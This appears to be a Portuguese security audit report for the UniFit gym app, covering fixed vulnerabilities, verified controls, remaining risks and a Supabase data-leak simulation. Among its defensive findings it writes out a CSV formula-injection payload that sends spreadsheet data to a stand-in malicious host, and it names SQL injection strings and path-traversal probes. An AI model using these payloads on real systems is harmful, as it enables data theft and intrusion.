# Relatório de testes de segurança — UniFit

**Data:** 16/11/2026  ·  **Versão analisada:** V1.0.1 + correções da rodada de QA
**Escopo:** o projeto inteiro: API (FastAPI), frontend (React/Vite), banco (Postgres/Supabase), Docker/nginx,
dependências, segredos e a exposição pela internet (túnel cloudflared).
**Testes automáticos:** `backend/tests/test_seguranca.py` (122 casos). Cada teste cita o item deste documento (S1, C1...).

## 1. Resumo

| | Antes | Depois |
|---|---|---|
| Vulnerabilidades encontradas no código/configuração | 11 (S1–S11) | 0 abertas (todas corrigidas) |
| Tentativas de vazamento direto no banco (seção 7) | 14 | 0 com sucesso |
| Vulnerabilidades conhecidas em dependências (npm) | 5 (2 altas, 3 moderadas) | 0 |
| Vulnerabilidades conhecidas em dependências (Python) | 26 (starlette, pillow, setuptools) | 0 |
| Testes automáticos de segurança | 0 | 122, todos passando |

Riscos que continuam e dependem de decisão ou de infraestrutura estão na seção 5.

## 2. Metodologia

Referências: **OWASP Top 10 (2021)** e **OWASP API Security Top 10 (2023)**.

1. **Revisão de código** de todas as rotas, dependências de autenticação/autorização, serviços e configuração.
2. **Testes dinâmicos** contra o sistema rodando (local e pelo túnel): JWT forjado (`alg: none`), CORS, leitura
   de arquivos pelo servidor do Vite, cabeçalhos HTTP, origem do IP do cliente.
3. **Auditoria de dependências:** `npm audit` (frontend) e `pip-audit` (backend).
4. **Busca de segredos** nos arquivos versionados e em todo o histórico do git.
5. **Auditoria do banco** (somente leitura no catálogo do Postgres) e **simulação de vazamento** com os papéis da
   API pública do Supabase (seção 7).
6. **Testes automatizados** (pytest) que reproduzem cada ataque e passam a proteger contra regressão.

Ferramentas: pytest + TestClient, PyJWT, curl, cloudflared, npm audit, pip-audit.

## 3. Vulnerabilidades encontradas e corrigidas

| ID | Vulnerabilidade | Severidade | OWASP | Status |
|---|---|---|---|---|
| S1 | IP forjável no `X-Forwarded-For` (produção) anulava o limite de login por IP | **Alta** | A07 / API4 | Corrigida |
| S2 | Pelo Vite/túnel todos os usuários tinham o mesmo IP: uma pessoa travava o login de todos | **Média** | A04 / API4 | Corrigida |
| S3 | Sessão (JWT) e API keys continuavam valendo depois da troca de senha | **Média** | A07 | Corrigida |
| S4 | Dependências com vulnerabilidades conhecidas | **Alta** | A06 | Corrigida |
| S5 | Sem cabeçalhos de segurança (clickjacking, CSP, nosniff); CORS liberando todos os métodos/cabeçalhos | **Média** | A05 | Corrigida |
| S6 | Swagger e `/openapi.json` públicos | Baixa | A05 / API9 | Corrigida (configurável) |
| S7 | Cadastro público sem limite: criação de contas em massa e varredura de CPF/e-mail | **Média** | API4 / A04 | Corrigida |
| S8 | Injeção de fórmula no CSV exportado (CSV injection) | **Média** | A03 | Corrigida |
| S9 | `JWT_SECRET` sem tamanho mínimo | Baixa | A02 | Corrigida |
| S10 | Instrutor recebia (e buscava por) o CPF de todos os alunos | **Média** | API3 / LGPD | Corrigida |
| S11 | Banco sem RLS nem bloqueio permanente para os papéis da API pública do Supabase | Baixa (sem exposição hoje) | A01 / A05 | Corrigida (migração 010) |

### S1 — IP forjável no `X-Forwarded-For` (produção com Docker)
- **Onde:** `frontend/nginx.conf` + `docker-compose.yml` (`FORWARDED_ALLOW_IPS: "*"`).
- **Problema:** o nginx usava `$proxy_add_x_forwarded_for`, que **acrescenta** o IP real ao cabeçalho enviado pelo
  cliente. Com `*`, o uvicorn confia no cabeçalho inteiro e usa o **primeiro** IP da lista, que é o que o
  atacante escreveu (conferido no código do uvicorn 0.32, `get_trusted_client_host`).
- **Ataque:** mandar `X-Forwarded-For: <IP aleatório>` em cada tentativa de senha. O limite de 20 erros por IP
  nunca dispara, e dá para testar senhas comuns em todas as contas (credential stuffing).
- **Correção:**
  - O nginx agora **sobrescreve** o cabeçalho: `proxy_set_header X-Forwarded-For $remote_addr`.
  - O backend lê o IP com `limite.ip_do_cliente`: percorre a lista de trás para frente, pula só os proxies
    confiáveis e só usa o cabeçalho quando a conexão vem de um proxy confiável.
- **Testes:** `test_forjar_x_forwarded_for_nao_escapa_do_limite_por_ip`, `test_ip_do_cliente[...]`.

### S2 — Atrás do Vite/túnel, todos os usuários tinham o mesmo IP
- **Onde:** `backend/app/routers/auth.py` (login, esqueci a senha) e o proxy do Vite.
- **Como foi comprovado:** subimos um backend "eco" que devolve o IP visto e o acessamos pelo Vite e por um
  túnel cloudflared de teste:

  | Acesso | IP que o backend via | `X-Forwarded-For` recebido |
  |---|---|---|
  | Navegador no PC | `::ffff:127.0.0.1` | `::ffff:127.0.0.1` |
  | Pelo túnel (internet) | `::1` | `<IP real do visitante>,::1` |
  | Pelo túnel, com cabeçalho forjado | `::1` | `6.6.6.6,<IP real>,::1` |

  O uvicorn só confia em `127.0.0.1` (IPv4 literal). O Vite chega como `::1` ou `::ffff:127.0.0.1`, então
  **todo visitante do túnel tinha o mesmo IP**.
- **Ataque (negação de serviço):**
  - 20 senhas erradas de qualquer pessoa bloqueavam o login de **todos** por 15 minutos.
  - 10 pedidos de "esqueci a senha" bloqueavam a recuperação de todos.
- **Correção:** a mesma função `ip_do_cliente` (S1). O loopback em todas as formas conta como proxy confiável, e
  o IP real é o último da lista que não é loopback. O Cloudflare acrescenta o IP real no fim, então o valor
  forjado no começo da lista é ignorado.
- **Testes:**
  - `test_atras_do_tunel_um_atacante_nao_bloqueia_o_login_de_todos`
  - `test_limite_por_email_vale_mesmo_trocando_de_ip`

### S3 — Sessão e API keys sobreviviam à troca de senha
- **Onde:** `backend/app/security.py`, `deps.py`, `services/recuperacao.py`.
- **Problema:** o JWT só tinha `sub`, `perfil` e `exp`. Quem roubou um token (ou a senha) continuava logado por até
  60 minutos depois de a vítima trocar a senha. Uma API key criada pelo invasor **nunca** expirava.
- **Correção:**
  - O token ganhou o campo `sv`, "versão da senha": um HMAC-SHA256 do hash bcrypt atual. A cada requisição
    ele é comparado com o hash do banco. Trocar a senha, por qualquer caminho, invalida todos os tokens anteriores.
  - Tokens sem `sv`, `exp` ou `sub` são recusados.
  - Redefinir a senha pelo "esqueci a senha" também revoga todas as API keys da conta.
  - Um `sub` inválido agora dá 401 em vez de erro 500.
- **Efeito colateral esperado:** quem estava logado antes da atualização precisa entrar de novo uma vez.
- **Testes:**
  - `test_redefinir_senha_derruba_tokens_emitidos_antes`
  - `test_redefinir_senha_revoga_as_api_keys`
  - `test_trocar_senha_pelo_script_tambem_derruba_o_token`
  - `test_token_sem_versao_da_senha_formato_antigo_e_recusado`
  - `test_sub_invalido_da_401_e_nao_500`

### S4 — Dependências com vulnerabilidades conhecidas

| Pacote | Versão | Problemas | Corrigido para |
|---|---|---|---|
| starlette (base da FastAPI) | 0.46.2 | 14 avisos (PYSEC-2026-161, -248, -249, -1941, -1942, -2280, -2281) | 1.10.0 (FastAPI 0.115 → 0.163) |
| pillow (via torchvision) | 12.3.0 | 11 CVEs | 13.0.0 |
| setuptools | 84.0.0 | GHSA-xmj3-9gf7-h52w | 84.1+ |
| follow-redirects (via axios) | 1.16.1 | **alta**: credenciais seguindo redirecionamento | 1.16.3 |
| react-router | 6.30.6 | open redirect com `\`, injeção em SSR | 7.18.5 |
| vite / esbuild | 5.4.21 / 0.21.5 | **alta**: burla de `server.fs.deny` **no Windows**, path traversal em `.map`, execução de comando via launch-editor | vite 7.3.8 |

O caso do vite era o mais sério para este projeto: o servidor de desenvolvimento roda no Windows e estava
**exposto na internet pelo túnel**. No teste manual, as versões antigas ainda bloqueavam `.env` e arquivos fora do
frontend (403), mas os avisos descrevem justamente formas de burlar esse bloqueio no Windows.

Depois das atualizações: `npm audit` = **0 vulnerabilidades**; `pip-audit` = **0** (só o torchvision não pôde ser
auditado: é um build do próprio PyTorch, `+cpu`, fora do PyPI). O build do frontend e a suíte do backend passam.

### S5 — Cabeçalhos de segurança e CORS
- **Antes:** a API e o site não mandavam nenhum cabeçalho de proteção, e o CORS aceitava qualquer método e cabeçalho.
  Sem CSP, um XSS poderia carregar scripts de fora e enviar o token (guardado no `localStorage`) para outro domínio.
- **Correção:**
  - **API** (middleware em `backend/app/main.py`):
    - `X-Content-Type-Options: nosniff` e `X-Frame-Options: DENY`;
    - `Referrer-Policy: no-referrer`, que importa porque o link de troca de senha leva o token na URL;
    - `Cache-Control: no-store`, para que dados pessoais e financeiros não fiquem em cache;
    - `Content-Security-Policy: default-src 'none'; frame-ancestors 'none'`.
  - **Site em produção** (`frontend/nginx/seguranca.conf`):
    - os mesmos cabeçalhos;
    - CSP restrita (`script-src 'self'`, `connect-src 'self'`, `frame-ancestors 'none'`, `object-src 'none'`);
    - `Permissions-Policy` e `server_tokens off`;
    - HSTS deixado pronto, comentado, para quando houver HTTPS.
  - **Vite (dev/túnel):** os mesmos cabeçalhos, sem CSP, porque o modo de desenvolvimento do React usa script inline.
  - **CORS:** só os métodos usados e os cabeçalhos `Authorization`, `Content-Type` e `X-API-Key`.
- **Testes:** `test_respostas_da_api_tem_cabeçalhos_de_seguranca`, `test_cors_nao_libera_site_desconhecido`.

### S6 — Documentação da API pública
- `/docs` e `/openapi.json` entregavam a qualquer visitante o mapa completo da API: rotas, parâmetros e esquemas.
- **Correção:** a variável `DOCS_ATIVO`. No `docker-compose.yml` (produção) ela fica `false`; em desenvolvimento
  continua `true` para o Swagger seguir disponível.

### S7 — Cadastro público sem limite
- **Problemas:**
  - `/auth/cadastro` e `/auth/cadastro-equipe` aceitavam pedidos sem limite.
  - Dava para criar milhares de contas, e cada uma custa um bcrypt no servidor (negação de serviço).
  - As mensagens de conflito (409) permitiam **varrer CPFs** e descobrir quem é aluno da academia. Isso é um dado
    pessoal (LGPD).
- **Correção:** limite de 10 cadastros por IP a cada 15 minutos (`CADASTRO_MAX_POR_IP`), usando o mesmo IP real de S1/S2.
- **Testes:** `test_cadastro_publico_tem_limite_por_ip`, `test_cadastro_publico_nao_cria_administrador`.

### S8 — Injeção de fórmula no CSV exportado
- **Onde:** `frontend/src/pages/Alunos.jsx` (botão "Exportar").
- **Ataque:**
  1. Um aluno se cadastra pelo app com o nome `=HYPERLINK("http://site-malicioso/?d="&C2;"Clique")`.
  2. A recepção exporta a lista e abre no Excel.
  3. A célula vira fórmula. Ela pode enviar dados de outras células, como o CPF, para fora, ou induzir um clique.
     As aspas do CSV não impedem isso.
- **Correção:** a função `celulaSegura` põe um apóstrofo antes de valores que começam com `=`, `+`, `-`, `@`,
  tabulação ou quebra de linha, e o Excel passa a tratá-los como texto. Números e telefones (`+55 11 9...`) não mudam.
- **Teste:** manual (o frontend não tem suíte de testes automatizados).

### S9 — `JWT_SECRET` sem tamanho mínimo
- Com um segredo curto, um único token capturado permite descobrir o segredo por força bruta offline e assinar
  tokens de administrador.
- **Correção:** o backend não sobe com `JWT_SECRET` com menos de 32 caracteres, e a mensagem de erro ensina a gerar
  um segredo forte. O segredo atual tem 64 caracteres.

### S10 — CPF de todos os alunos visível para o instrutor
- **Onde:** `GET /alunos` (`backend/app/routers/gestao_alunos.py`).
- **Problema:** o instrutor, que só monta treinos, recebia o CPF completo dos alunos (até 200 por chamada) e podia
  buscar alunos por trechos do CPF. Isso fere a **minimização** da LGPD (art. 6º, III) e amplia o estrago se uma
  conta de instrutor for comprometida.
- **Correção:** para o instrutor o campo `cpf` vem vazio e a busca por CPF é ignorada. Recepção e administrador
  continuam vendo.
- **Teste:** `test_instrutor_nao_ve_nem_busca_cpf`.

### S11 — Banco sem RLS e sem bloqueio permanente para a Data API do Supabase
- **Contexto:**
  - O Supabase publica automaticamente uma API REST (PostgREST) com os papéis `anon` e `authenticated`.
  - A chave do `anon` é pública por definição: fica no código de qualquer frontend que use o Supabase.
- **Situação encontrada:**
  - Hoje esses papéis **não** têm acesso ao schema `unifit`, então não há vazamento (seção 7).
  - Mas nenhuma tabela tinha RLS, e não havia nada impedindo um `GRANT` futuro.
  - Um clique em "Exposed schemas" mais um GRANT bastariam para CPF, telefone e hash de senha ficarem acessíveis
    a qualquer pessoa.
- **Correção:** `backend/banco/010_rls_e_permissoes.sql`.
  - Liga o RLS em todas as tabelas, sem políticas: para esses papéis toda consulta volta vazia.
  - Revoga tudo de `anon`, `authenticated` e `PUBLIC`, inclusive nos privilégios padrão de tabelas futuras.
  - O backend conecta como dono das tabelas, com `BYPASSRLS`, e não é afetado.
  - O banco de teste já é criado com essa migração, e a suíte inteira passa com ela.
- **Testes:** `test_rls_ligado_em_todas_as_tabelas`, `test_papeis_da_api_publica_do_supabase_nao_leem_nada[...]`.
- **Aplicada no banco real em 16/11/2026** pelo SQL Editor do Supabase. Conferido: RLS ligado em 17 de 17 tabelas, 0 permissões para `anon`/`authenticated`/`PUBLIC`, a simulação de vazamento (7.1) repetida com 14 de 14 tentativas bloqueadas, e o app funcionando normalmente.

## 4. Controles verificados que já estavam corretos

| ID | Controle | Como foi verificado |
|---|---|---|
| C1 | Toda rota exige login, e cada perfil só alcança as suas | Teste varre **todas as 77 rotas** lidas do OpenAPI: sem token → 401; aluno nas rotas da equipe → 403; equipe na área do aluno → 403. Rota nova entra no teste sozinha |
| C2 | JWT resistente a adulteração | Recusados: `alg: none`, outro segredo, vencido, payload trocado com a assinatura antiga. O perfil escrito no token não dá poder: vale o do banco |
| C3 | Limite de tentativas de login por e-mail | 5 erros numa conta bloqueiam essa conta mesmo vindo de vários IPs |
| C4 | Sem injeção de SQL | Todo acesso usa SQLAlchemy com parâmetros. Cargas como `' OR '1'='1`, `UNION SELECT`, `DROP TABLE` e `\` nas buscas de alunos, pagamentos e matrículas: 200 sem vazar linhas, sem erro 500 |
| C5 | Sem acesso a dados de outra pessoa (IDOR) | Aluno não informa pagamento de outro e não apaga sessão de outro; ninguém revoga nem vê API key de outro, e aluno não tem API key (Sprint 10). Campos extras (`usuario_id`, `id`, `email`) em "Meus dados" são ignorados (mass assignment) |
| C6 | Dados sensíveis protegidos | Senhas em bcrypt; API keys e tokens de troca de senha guardados só como SHA-256; nenhuma resposta traz hash, `token_hash` ou a chave completa (só na criação) |
| C7 | Upload da análise de postura | Só administrador e instrutor; extensões de vídeo em lista fechada (`.exe`, `.html`, `video.mp4.php` → 422); tamanho máximo de 100 MB gravado em blocos; arquivo temporário apagado depois |
| C8 | Segredos fora do repositório | `.env` no `.gitignore`. A busca pelas senhas e chaves reais em **todo o histórico do git** não encontrou nada. Scripts de administração pedem a senha com `getpass` |
| C9 | Servidor do Vite não entrega arquivos sensíveis | Tentativas de ler `.env`, `backend/app/config.py` e `C:/Windows/win.ini` por `/@fs/`, `?raw`, `?import&raw??` e `../` → 403 ou página do app |
| C10 | "Esqueci a senha" não revela quem tem conta | Mesma resposta e mesmo tempo para conta existente e inexistente; link de uso único, 30 minutos, com limite de pedidos |
| C11 | Cadastro público não cria administrador | `perfil: "administrador"` em `/auth/cadastro-equipe` → 422; em `/auth/cadastro` o campo é ignorado (vira aluno); pedido da equipe só entra depois da aprovação |
| C12 | Login não revela quais e-mails existem | O e-mail inexistente também passa pelo bcrypt (B10 da rodada de QA) |

## 5. Riscos que continuam (recomendações)

| ID | Risco | Recomendação |
|---|---|---|
| R1 | Token de login no `localStorage`: um XSS conseguiria lê-lo | Mitigado: o React escapa tudo, não há `dangerouslySetInnerHTML` e a CSP de produção bloqueia script externo. O ideal é cookie `HttpOnly` + `SameSite`, o que muda a autenticação inteira |
| R2 | ~~Limites de tentativa em memória~~ | **Resolvido em 30/11/2026:** os limites ficam no banco (`limite_eventos`, migração 013), não zeram ao reiniciar e valem para vários processos. Ver `proximos-passos-sprint06.md`, item 6 |
| R3 | O túnel publica o **servidor de desenvolvimento** | Para demonstração, publique o build de produção (`docker compose up`, porta 8080, com nginx, CSP e Swagger desligado). Deixe `BENCHMARK_ATIVO=false` enquanto estiver exposto (o benchmark ocupa a CPU) |
| R4 | **Banco: credencial do backend é o superusuário do projeto** | O backend usa o usuário `postgres` (com `BYPASSRLS`) com uma senha curta, baseada em nome + números. O endereço do banco (porta 5432) aceita conexões de qualquer lugar da internet. Quem adivinhar essa senha ou obtiver o `.env` lê e apaga **tudo**, inclusive o outro projeto que está no mesmo banco. Recomendações na seção 7. **Sprint 08:** script `banco/016_usuario_backend.sql` pronto e testado; falta trocar a senha e aplicar |
| R5 | Trilha de auditoria parcial | **Financeiro resolvido em 30/11/2026:** baixa, reabertura, recusa de informe e cancelamento de mensalidade ficam na tabela `auditoria` (quem e quando). Ainda não registrado: mudança de perfil/ativação de usuários e mudanças de matrícula (OWASP A09) |
| R6 | Política de senha simples (mínimo 8) | **2FA (TOTP) feito na Sprint 08**, opcional e recomendado ao administrador (`docs/melhorias-sprint08.md`). Senhas muito comuns (lista de vazadas, um caractere repetido) **recusadas desde a Sprint 09** (`app/senhas_comuns.py`) |
| R7 | ~~Logout não invalida o token no servidor~~ | **Resolvido na Sprint 08:** "Sair" revoga o token na hora e "Sair de todos os aparelhos" derruba todas as sessões (migração 015) |
| R8 | Sem HTTPS na configuração do Docker | Em produção, colocar um proxy com certificado (Caddy, Cloudflare, Nginx + Let's Encrypt) e ativar o HSTS já preparado em `seguranca.conf`. O túnel cloudflared já usa HTTPS |
| R9 | Remetente `@gmail.com` enviado pelo Brevo | Falha no DMARC do Gmail: os e-mails de troca de senha podem cair no spam, e fica mais fácil alguém imitá-los. Use um domínio próprio com SPF/DKIM |
| R10 | Mensagens de conflito do cadastro ainda indicam se o CPF/e-mail existe | Mantido por usabilidade (o aluno precisa saber que deve procurar a recepção). Mitigado pelo limite de S7 |

## 6. Como reproduzir

Na pasta `backend`:

```bash
python -m pytest tests/test_seguranca.py          # só a bateria de segurança (~6 min, banco remoto)
python -m pytest                                  # suíte completa
pip install pip-audit && pip-audit -r requirements.txt
```

Na pasta `frontend`:

```bash
npm audit
```

### Implantação das correções
1. Backend: `pip install -r requirements.txt` no ambiente que roda o uvicorn (FastAPI 0.163 / starlette 1.10) e
   reiniciar.
2. Frontend: `npm install` e reiniciar o `npm run dev` (vite 7).
3. Docker: `docker compose build && docker compose up -d`. A sintaxe do novo `nginx.conf` não foi validada nesta
   máquina (sem Docker); confira com `docker compose up` e `docker compose logs frontend`.
4. Todos os usuários precisam entrar de novo uma vez (o token ganhou a versão da senha, S3).

### Arquivos alterados
- **Backend:**
  - `app/limite.py`: IP real do cliente e limite de cadastro.
  - `app/security.py`, `app/deps.py`: versão da senha no token.
  - `app/services/recuperacao.py`: revoga as API keys na troca de senha.
  - `app/main.py`: cabeçalhos, CORS e Swagger configurável.
  - `app/config.py`: `JWT_SECRET` mínimo e `DOCS_ATIVO`.
  - `app/routers/gestao_alunos.py`: CPF escondido do instrutor.
  - `banco/010_rls_e_permissoes.sql` (novo).
  - `app/routers/auth.py`, `requirements.txt`, `tests/conftest.py`, `tests/test_seguranca.py` (novo).
- **Frontend:**
  - `nginx.conf`, `nginx/seguranca.conf` (novo), `Dockerfile`, `vite.config.js`.
  - `src/pages/Alunos.jsx`: CSV.
  - `package.json` e `package-lock.json`.
- **Raiz:** `docker-compose.yml`, `.env.example`.

## 7. Banco de dados: dá para vazar dados?

Auditoria feita no banco real (Supabase, Postgres 17.6) só com consultas ao catálogo e em transações desfeitas
no fim (`ROLLBACK`). Nenhum dado de usuário foi lido; só contagens.

### 7.1 Simulação de vazamento pela API pública do Supabase

O atacante usa a chave pública do Supabase (papel `anon`) ou cria uma conta no Auth do Supabase (papel
`authenticated`). Para simular, o teste assume cada papel (`SET LOCAL ROLE`) e tenta:

| Tentativa | `anon` | `authenticated` |
|---|---|---|
| Ler `usuarios` (e-mails, hash de senha) | Bloqueado (permission denied) | Bloqueado |
| Ler `alunos` (CPF, telefone, nascimento, peso) | Bloqueado | Bloqueado |
| Ler `pagamentos` | Bloqueado | Bloqueado |
| Ler `senha_tokens` / `api_keys` | Bloqueado | Bloqueado |
| Promover alguém a administrador (`UPDATE usuarios`) | Bloqueado | Bloqueado |
| Apagar alunos (`DELETE`) | Bloqueado | Bloqueado |
| Descobrir o nome das tabelas (`information_schema`) | 0 tabelas visíveis | 0 tabelas visíveis |

**Resultado: nenhum vazamento.** O schema `unifit` não concede `USAGE` a esses papéis. Com a migração 010, mesmo
um GRANT acidental no futuro não expõe nada, por causa do RLS sem políticas.

Também verificado:
- As 4 tabelas de outro projeto (estacionamento) no schema `public` têm RLS ligado e sem políticas: o `anon` vê 0
  linhas.
- Não há buckets de Storage.
- Não há funções `SECURITY DEFINER` no schema.

### 7.2 Outros achados no banco

| Item | Situação | Risco |
|---|---|---|
| Conexão do backend | TLS 1.3 (`sslmode=require`) | OK |
| Conexão **sem** SSL | Era aceita (teste com `sslmode=disable` conectou). **Corrigido em 16/11/2026:** "Enforce SSL" ligado no Supabase; o mesmo teste agora é recusado e o backend segue conectando com TLS | Resolvido |
| Usuário do backend | `postgres`, com `BYPASSRLS` | Alto se a senha vazar: sem limite do que dá para ler/apagar |
| Senha do banco | Curta e previsível (nome + números) | Alto: a porta 5432 do Supabase é acessível pela internet |
| Dados pessoais | CPF, telefone, e-mail, nascimento, peso/altura e resultados da análise de postura em texto puro | Médio (LGPD: peso/altura/postura são dados de saúde, considerados sensíveis) |
| Projetos misturados | O mesmo banco guarda outro projeto (estacionamento) | A credencial de um dá acesso ao outro |

### 7.3 O que fazer (no painel do Supabase, sem mudar código)
1. **Trocar a senha do banco** por uma aleatória de 32+ caracteres (Project Settings → Database → Reset database
   password) e atualizar o `.env`.
2. ~~**Ligar "Enforce SSL"**~~ **feito** (Database → Settings → SSL Configuration), e o teste confirmou
   que conexão sem criptografia é recusada.
3. **Network Restrictions:** liberar a porta do banco só para os IPs do servidor do backend.
4. ~~**Rodar a migração `010_rls_e_permissoes.sql`.**~~ **feito** em 16/11/2026.
5. **Usuário próprio para o backend** (menor privilégio): um papel com `SELECT/INSERT/UPDATE/DELETE` só no schema
   `unifit`, sem `BYPASSRLS` e sem acesso ao outro projeto. Com o RLS ligado, esse papel precisa de políticas que o
   liberem. Isso exige testes antes de ir para produção.
6. **Separar os projetos** em bancos (projetos Supabase) diferentes.
7. Avaliar **criptografia de coluna** para o CPF (`pgcrypto`) e uma política de retenção para dados de ex-alunos.
